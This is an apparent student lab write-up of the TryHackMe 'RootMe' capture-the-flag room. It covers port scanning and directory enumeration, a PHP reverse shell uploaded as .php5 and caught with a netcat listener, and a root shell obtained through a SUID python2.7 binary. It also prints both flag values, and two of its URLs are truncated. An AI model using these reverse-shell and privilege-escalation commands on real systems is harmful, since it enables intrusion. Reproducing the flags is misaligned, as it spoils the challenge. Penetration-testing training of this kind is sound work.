# # Lab 5: TryHackMe Vulnerable Machine Walkthrough — RootMe

## 1. Target Information
* **Room Name:** RootMe
* **Room URL:** https://tryhackme.com
* **Target IP Address:** `10.48.153.244`
* **Attacker OS / IP:** Kali Linux (`192.168.140.213` via OpenVPN `tun0`)
* **Operating System:** Ubuntu Linux (Apache 2.4.41 / OpenSSH 8.2p1)



## 2. Methodology Used
This penetration test followed the standard **Penetration Testing Execution Standard (PTES)** phases:
1. **Reconnaissance:** Active port scanning and service/version enumeration using `nmap`.
2. **Enumeration:** Web directory brute-forcing using `gobuster` to identify hidden endpoints.
3. **Exploitation:** Bypassing file upload extension filtering using an alternative PHP extension (`.php5`) to gain an initial reverse shell (`www-data`).
4. **Privilege Escalation:** Auditing SUID binaries (`find`) and exploiting a misconfigured root-owned Python binary (`/usr/bin/python2.7`) via GTFOBins to obtain full `root` access.



## 3. Step-by-Step Walkthrough

### Phase 1: Reconnaissance
Scanned the target IP for open ports, default scripts, and service versions:
```bash
nmap -Pn -sC -sV 10.48.153.244
```
* **Findings:**
  * `22/tcp` — OpenSSH 8.2p1 Ubuntu
  * `80/tcp` — Apache httpd 2.4.41 (`HackIT - Home`)

<img width="866" height="440" alt="01_nmap" src="https://github.com/user-attachments/assets/4e70db1b-fc2d-4a60-8916-4503daf3340d" />
---

### Phase 2: Web Directory Enumeration
Enumerated hidden web directories on port 80 using `gobuster`:
```bash
gobuster dir -u http://10.48.153.244 -w /usr/share/wordlists/dirb/common.txt
```
* **Findings:**
  * `/panel/` (Status: 301) — File upload form
  * `/uploads/` (Status: 301) — Directory storing uploaded files

<img width="849" height="806" alt="02_gobuster" src="https://github.com/user-attachments/assets/358bea84-83a3-49b3-b300-4ec6eddbe69c" />
---

### Phase 3: Exploitation (File Upload Bypass & Initial Access)
1. Copied Kali's PHP reverse shell and renamed it to `.php5` to bypass the `.php` extension filter:
   ```bash
   cp /usr/share/webshells/php/php-reverse-shell.php shell.php5
   sed -i 's/127.0.0.1/192.168.140.213/g' shell.php5
   ```
2. Started a Netcat listener on port `1234`:
   ```bash
   nc -lvnp 1234
   ```
3. Uploaded `shell.php5` via `http://10.48.153` and triggered it by visiting `http://10.48.153`.

<img width="919" height="714" alt="03_upload" src="https://github.com/user-attachments/assets/8b157885-eba1-4979-bc99-05fa94cca3c0" />

4. Once connected as `www-data`, located and read `user.txt`:
   ```bash
   whoami
   cat /var/www/user.txt
   ```

<img width="948" height="273" alt="04_user_flag" src="https://github.com/user-attachments/assets/c93e3871-e83a-4514-a5ba-fa0b361c828c" />

---

### Phase 4: Privilege Escalation (SUID Exploitation)
1. Searched for binaries with the SUID bit set owned by `root`:
   ```bash
   find / -user root -perm -4000 2>/dev/null
   ```
   * **Finding:** `/usr/bin/python2.7` has the SUID bit enabled.

<img width="789" height="811" alt="05_suid" src="https://github.com/user-attachments/assets/63f9be59-0aae-4ff0-a00d-0b00c282bda4" />

2. Spawned a privileged root shell using Python's `os.execl` with the `-p` flag (GTFOBins) and read `root.txt`:
   ```bash
   /usr/bin/python2.7 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
   whoami
   cat /root/root.txt
   ```

<img width="293" height="77" alt="06_root_flag" src="https://github.com/user-attachments/assets/8bd7354a-505d-4ab2-844b-7dcc8afc7340" />

---

## 4. Captured Flags

| Flag Type | Location | Value |
| :--- | :--- | :--- |
| **User Flag** | `/var/www/user.txt` | `THM{y0u_g0t_a_sh3ll}` |
| **Root Flag** | `/root/root.txt` | `THM{pr1v1l3g3_3sc4l4t10n}` |
tryhackmeLab
